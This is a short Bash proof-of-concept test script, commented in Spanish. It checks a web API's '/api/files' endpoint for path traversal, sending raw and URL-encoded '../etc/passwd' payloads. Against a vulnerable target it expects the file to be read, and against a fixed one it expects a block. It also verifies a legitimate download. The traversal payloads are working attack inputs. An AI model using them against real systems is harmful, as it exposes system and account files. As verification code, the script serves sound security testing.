#!/usr/bin/env bash
# V06 - Path traversal (CWE-22). Lee /etc/passwd (incl. ruta codificada).
POC_ID=V06; source "$(dirname "$0")/lib.sh"
RAW="$(curl -s --get "$BASE/api/files" --data-urlencode "file=../../../../../../etc/passwd")"
ENC="$(curl -s "$BASE/api/files?file=..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd")"
record "GET /api/files?file=../../etc/passwd" "$RAW"
record "GET /api/files?file=..%2f..%2fetc%2fpasswd (codificado)" "$ENC"
LEGIT="$(curl -s "$BASE/api/files?file=lucia-ferro.txt")"
record "GET /api/files?file=lucia-ferro.txt (legitimo)" "$LEGIT"
BAD="$(curl -s -o /dev/null -w '%{http_code}' "$BASE/api/files?file=%25zz")"
record "GET /api/files?file=%25zz (codificacion mal formada), codigo HTTP" "$BAD"
if [ "$TARGET" = vulnerable ]; then
  echo "$RAW" | grep -q "root:x:0:0" && pass "/etc/passwd leido fuera del directorio" || fail "no hubo traversal"
else
  { echo "$RAW"; echo "$ENC"; } | grep -q "root:x:0:0" && fail "aun hay traversal"
  [ "$BAD" = 400 ] || fail "codificacion mal formada devuelve $BAD en vez de 400"
  echo "$LEGIT" | grep -q "HOJA DE VIDA" && pass "traversal (crudo y codificado) bloqueado y descarga legitima OK" || fail "la descarga legitima se rompio"
fi
